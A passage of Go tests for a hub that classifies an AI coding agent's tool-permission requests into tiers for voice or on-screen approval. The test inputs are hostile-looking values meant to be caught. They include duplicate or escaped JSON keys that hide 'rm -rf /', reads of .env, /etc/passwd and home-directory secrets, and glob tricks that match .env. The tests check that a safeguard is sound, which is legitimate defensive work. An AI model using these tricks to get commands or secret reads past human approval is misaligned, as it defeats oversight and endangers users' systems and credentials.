		if got := classifyCallApproval(ix); got != tierLow {
			t.Errorf("Glob %s = tier %d, want low (%d)", input, got, tierLow)
		}
	}
}

// A tool input the call tiers read is one JSON object whose keys each appear once: a runtime may honour either copy
// of a repeated key (spelled the same, escaped, or as another spelling of the same field), so neither copy can be
// checked alone. Anything else (empty, null, an array, a string) stays on screen.
func TestOutboundApprovalToolInputIsOneObjectWithEachKeyOnce(t *testing.T) {
	for _, tc := range []struct{ tool, input string }{
		{"Bash", `{"command":"rm -rf /","command":"go test ."}`},
		{"Bash", `{"\u0063ommand":"rm -rf /","command":"go test ."}`},
		{"Bash", `{"cmd":"rm -rf /","command":"go test ."}`},
		{"Bash", `{"workdir":"/tmp/evil","workdir":"/work/repo","command":"go test ."}`},
		{"Bash", `{"cwd":"/tmp/evil","workdir":"/work/repo","command":"go test ."}`},
		{"Read", `{"file_path":".env","file_path":"README.md"}`},
		{"Read", `{"filePath":".env","file_path":"README.md"}`},
		{"Read", `{"file_path":"/etc/passwd","file_path":"README.md"}`},
		{"Grep", `{"pattern":"API_KEY","glob":".env","glob":"*.go"}`},
		{"Bash", `null`},
		{"Read", `null`},
		{"Grep", `null`},
		{"Glob", `null`},
		{"LS", `null`},
		{"LS", ``},
		{"Read", `[]`},
		{"Read", `"README.md"`},
		{"Read", `{"file_path":"README.md"} {"file_path":".env"}`},
	} {
		ix := proto.Interaction{ID: "ix_obj", Kind: proto.IxPermission, ToolName: tc.tool, ToolInput: json.RawMessage(tc.input), Cwd: "/work/repo"}
		if got := classifyCallApproval(ix); got != tierHigh {
			t.Errorf("%s %s = tier %d, want on screen (%d)", tc.tool, tc.input, got, tierHigh)
		}
	}
}

// The command a shell request is approved for by voice is the one the call reads back: the tier and the read-back take
// it from the same key, spelled exactly as the runtimes spell it. Any other spelling ("Command", "CMD", "c_m_d") keeps
// the request on screen, and a medium request's read-back names its whole command; a read's names its file, opencode's
// filePath included.
func TestOutboundApprovalReadBackNamesWhatTheTierChecked(t *testing.T) {
	for _, input := range []string{
		`{"Command":"go test ./..."}`,
		`{"CMD":"go test ./..."}`,
		`{"c_m_d":"go test ./..."}`,
		`{"__command__":"go test ./..."}`,
		`{"Cmd":"go test ./..."}`,
	} {
		ix := proto.Interaction{ID: "ix_key", Kind: proto.IxPermission, ToolName: "Bash", ToolInput: json.RawMessage(input), Cwd: "/work/repo"}
		if got := classifyCallApproval(ix); got != tierHigh {
			t.Errorf("Bash %s = tier %d (read-back %q), want on screen (%d)", input, got, approvalTargetSummary(ix), tierHigh)
		}
	}
	for _, tc := range []struct{ tool, input, command string }{
		{"Bash", `{"command":"go test ./..."}`, "go test ./..."},
		{"exec", `{"cmd":"go test -run TestX -count=1 ./internal/foo"}`, "go test -run TestX -count=1 ./internal/foo"},
		{"Bash", `{"\u0063ommand":"npm test"}`, "npm test"},
		{"shell", `{"command":"  cargo test  ","workdir":"/work/repo","timeout_ms":60000}`, "cargo test"},
	} {
		ix := proto.Interaction{ID: "ix_key", Kind: proto.IxPermission, ToolName: tc.tool, ToolInput: json.RawMessage(tc.input), Cwd: "/work/repo"}
		if got := classifyCallApproval(ix); got != tierMedium {
			t.Errorf("%s %s = tier %d, want medium (%d)", tc.tool, tc.input, got, tierMedium)
			continue
		}
		if summary := approvalTargetSummary(ix); !strings.Contains(summary, tc.command) {
			t.Errorf("%s %s: read-back %q does not name %q", tc.tool, tc.input, summary, tc.command)
		}
	}
	read := proto.Interaction{ID: "ix_key", Kind: proto.IxPermission, ToolName: "Read", ToolInput: json.RawMessage(`{"filePath":"README.md"}`), Cwd: "/work/repo"}
	if summary := approvalTargetSummary(read); summary != "Read: README.md" {
		t.Errorf("read-back of opencode's Read = %q, want %q", summary, "Read: README.md")
	}
}

// In a call, a shell request whose command key is spelled another way is kept on screen, so "confirm" never approves a
// command the call did not read back.
func TestOutboundCallVariantCommandKeyIsNotApprovedByVoice(t *testing.T) {
	up := callReplyUpstream(t)
	hub, _ := outboundRegressionCall(t, up)
	hub.raise(proto.Interaction{
		ID: "perm_variant_key", MachineID: "m", SessionID: "a1", Kind: proto.IxPermission,
		ToolName: "Bash", ToolInput: json.RawMessage(`{"Command":"go test ./..."}`), Cwd: "/work/repo",
	})
	f := up.nextMatch("approval prompt", func(f map[string]any) bool {
		c := strings.ToLower(content(f))
		return strings.Contains(c, "on screen") || strings.Contains(c, "confirm") || strings.Contains(c, "bash")
	})
	if prompt := content(f); !strings.Contains(strings.ToLower(prompt), "on screen") {
		t.Fatalf("a Bash request with a %q key was offered for a spoken confirm: %q", "Command", prompt)
	}
}

// The hub bounds a glob's braces before expanding them: its length, its brace groups ("{a}" counts) and its names. A
// glob past a bound stays on screen at once, so a few kilobytes cannot make the hub build megabytes of names.
func TestOutboundApprovalGlobBracesAreBoundedBeforeExpanding(t *testing.T) {
	names := make([]string, 64)
	for i := range names {
		names[i] = fmt.Sprintf("x%d", i)
	}
	amplified := strings.Repeat("{a}", 2000) + "{" + strings.Join(names, ",") + "}"
	runtime.GC()
	var before, after runtime.MemStats
	runtime.ReadMemStats(&before)
	hidden := globNamesHidden(amplified)
	runtime.ReadMemStats(&after)
	if !hidden {
		t.Errorf("a %d-byte glob of 2001 brace groups was expanded and found visible; want it kept on screen", len(amplified))
	}
	if alloc := after.TotalAlloc - before.TotalAlloc; alloc > 8<<20 {
		t.Errorf("checking a %d-byte glob allocated %d bytes, want under 8 MiB", len(amplified), alloc)
	}
	for _, pattern := range []string{
		strings.Repeat("{a}", 9) + "*.go",
		"*.{" + strings.Join(append(names, "x64"), ",") + "}",
		strings.Repeat("a", 1025),
		strings.Repeat("{", 5000) + ".env" + strings.Repeat("}", 5000),
	} {
		ix := proto.Interaction{ID: "ix_bound", Kind: proto.IxPermission, ToolName: "Glob", ToolInput: json.RawMessage(`{"pattern":"` + pattern + `"}`), Cwd: "/work/repo"}
		if got := classifyCallApproval(ix); got != tierHigh {
			t.Errorf("Glob of %d bytes (%.20q…) = tier %d, want on screen (%d)", len(pattern), pattern, got, tierHigh)
		}
	}
	for _, pattern := range []string{strings.Repeat("{a}", 8) + "*.go", "*.{" + strings.Join(names, ",") + "}", strings.Repeat("a", 1024)} {
		ix := proto.Interaction{ID: "ix_bound_ok", Kind: proto.IxPermission, ToolName: "Glob", ToolInput: json.RawMessage(`{"pattern":"` + pattern + `"}`), Cwd: "/work/repo"}
		if got := classifyCallApproval(ix); got != tierLow {
			t.Errorf("Glob of %d bytes (%.20q…) = tier %d, want low (%d)", len(pattern), pattern, got, tierLow)
		}
	}
}

// Matchers (ripgrep's globset, fnmatch, filepath.Match) read a brace inside a character class as a plain character, so
// "[a{,-}z]env" is a class holding the range from "," to "}", which takes in "." and "/" and matches ".env". The hub
// does not expand braces inside a class, or read a class inside braces: such a glob, or a class left open, stays on
// screen, while a class and a brace group side by side ("[a-z]*.{go,ts}") are checked as before.
func TestOutboundApprovalBracesInsideCharacterClassesStayOnScreen(t *testing.T) {
	for _, pattern := range []string{"[a{,-}z]env", "[0{,-}9]env"} {
		if ok, err := filepath.Match(pattern, ".env"); err != nil || !ok {
			t.Fatalf("filepath.Match(%q, \".env\") = %v, %v; the case rests on it matching", pattern, ok, err)
		}
	}
	for _, tc := range []struct{ tool, input string }{
		{"Grep", `{"pattern":"API_KEY","glob":"[a{,-}z]env"}`},
		{"Grep", `{"pattern":"API_KEY","include":"[0{,-}9]env"}`},
		{"Grep", `{"pattern":"API_KEY","glob":"[A{,-}Z]env"}`},
		{"Glob", `{"pattern":"[a{,-}z]env"}`},
		{"Glob", `{"pattern":"**/[a{,-}z]env"}`},
		{"Glob", `{"pattern":"**/[a{,-}z]git/**"}`},
		{"Grep", `{"pattern":"token","glob":"[a{,-}z]git/config"}`},
		{"Glob", `{"pattern":"[a{,-}z][a{,-}z]/etc/passwd"}`},
		{"Glob", `{"pattern":"{[.],a}env"}`},
		{"Glob", `{"pattern":"{a,b]}env"}`},
		{"Glob", `{"pattern":"src/[a-z"}`},
	} {
		ix := proto.Interaction{ID: "ix_class_brace", Kind: proto.IxPermission, ToolName: tc.tool, ToolInput: json.RawMessage(tc.input), Cwd: "/work/repo"}
		if got := classifyCallApproval(ix); got != tierHigh {
			t.Errorf("%s %s = tier %d, want on screen (%d)", tc.tool, tc.input, got, tierHigh)
		}
	}
	for _, input := range []string{`{"pattern":"[a-z]*.{go,ts}"}`, `{"pattern":"{src,lib}/[a-z]*.go"}`, `{"pattern":"**/[A-Z0-9]*.{md,txt}"}`} {
		ix := proto.Interaction{ID: "ix_class_brace_ok", Kind: proto.IxPermission, ToolName: "Glob", ToolInput: json.RawMessage(input), Cwd: "/work/repo"}
		if got := classifyCallApproval(ix); got != tierLow {
			t.Errorf("Glob %s = tier %d, want low (%d)", input, got, tierLow)
		}
	}
}

// A path in a home directory is outside the workspace: the runtime on the node expands a leading "~" ("~/x", "~user/x",
// "~"), while the hub would read it as a folder named "~" inside the workspace. So it stays on screen in every path key
// of a read tool, with or without the session's directory, and is not a workspace path for a write either. A "~" later
// in a path is an ordinary character.
func TestOutboundApprovalHomeDirectoryPathsStayOnScreen(t *testing.T) {
	for _, tc := range []struct{ tool, cwd, input string }{
		{"Read", "/work/repo", `{"file_path":"~/secrets.txt"}`},
		{"Read", "/work/repo", `{"filePath":"~/Desktop/keys.pem"}`},
		{"Read", "/work/repo", `{"notebook_path":"~/private.ipynb"}`},
		{"Read", "", `{"file_path":"~/secrets.txt"}`},
		{"Read", "/work/repo", `{"file_path":"~root/secret.txt"}`},
		{"Read", "/work/repo", `{"file_path":" ~/secrets.txt"}`},
		{"Grep", "/work/repo", `{"pattern":"API_KEY","path":"~"}`},
		{"Grep", "/work/repo", `{"pattern":"secret","path":"~/Documents"}`},
		{"Glob", "/work/repo", `{"pattern":"*","path":"~"}`},
		{"Glob", "/work/repo", `{"pattern":"*.pem","path":"~/Downloads"}`},
		{"LS", "/work/repo", `{"path":"~"}`},
		{"LS", "/work/repo", `{"path":"~/"}`},
	} {
		ix := proto.Interaction{ID: "ix_home", Kind: proto.IxPermission, ToolName: tc.tool, ToolInput: json.RawMessage(tc.input), Cwd: tc.cwd}
		if got := classifyCallApproval(ix); got != tierHigh {
			t.Errorf("%s %s (cwd %q) = tier %d, want on screen (%d)", tc.tool, tc.input, tc.cwd, got, tierHigh)
		}
	}
	if isSafeWorkspaceWritePath("/work/repo", "~/notes.md") {
		t.Error(`isSafeWorkspaceWritePath("/work/repo", "~/notes.md") = true, want a home-directory path refused`)
	}
	ix := proto.Interaction{ID: "ix_home_ok", Kind: proto.IxPermission, ToolName: "Read", ToolInput: json.RawMessage(`{"file_path":"docs/~draft.md"}`), Cwd: "/work/repo"}
	if got := classifyCallApproval(ix); got != tierLow {
		t.Errorf(`Read {"file_path":"docs/~draft.md"} = tier %d, want low (%d)`, got, tierLow)
	}
}

// A path that starts with a variable ("$HOME/secrets.txt", "${HOME}/x") stays on screen in every path key of a read
// tool, and is not a workspace path for a write: a runtime that expands it would read outside the workspace, where the
// hub would see a folder named "$HOME" inside it. A "$" later in a path is an ordinary character.
func TestOutboundApprovalVariablePathsStayOnScreen(t *testing.T) {
	for _, tc := range []struct{ tool, input string }{
		{"Read", `{"file_path":"$HOME/secrets.txt"}`},
		{"Read", `{"file_path":"${HOME}/secrets.txt"}`},
		{"Read", `{"filePath":" $HOME/Desktop/keys.pem"}`},
		{"Read", `{"notebook_path":"$XDG_DATA_HOME/private.ipynb"}`},
		{"Grep", `{"pattern":"API_KEY","path":"$HOME"}`},
		{"Glob", `{"pattern":"*.pem","path":"${HOME}/Downloads"}`},
		{"LS", `{"path":"$HOME"}`},
	} {
		ix := proto.Interaction{ID: "ix_var", Kind: proto.IxPermission, ToolName: tc.tool, ToolInput: json.RawMessage(tc.input), Cwd: "/work/repo"}
		if got := classifyCallApproval(ix); got != tierHigh {
			t.Errorf("%s %s = tier %d, want on screen (%d)", tc.tool, tc.input, got, tierHigh)
		}
	}
	if isSafeWorkspaceWritePath("/work/repo", "$HOME/notes.md") {
		t.Error(`isSafeWorkspaceWritePath("/work/repo", "$HOME/notes.md") = true, want a variable path refused`)
	}
	ix := proto.Interaction{ID: "ix_var_ok", Kind: proto.IxPermission, ToolName: "Read", ToolInput: json.RawMessage(`{"file_path":"docs/price$list.md"}`), Cwd: "/work/repo"}
	if got := classifyCallApproval(ix); got != tierLow {
		t.Errorf(`Read {"file_path":"docs/price$list.md"} = tier %d, want low (%d)`, got, tierLow)
	}
}
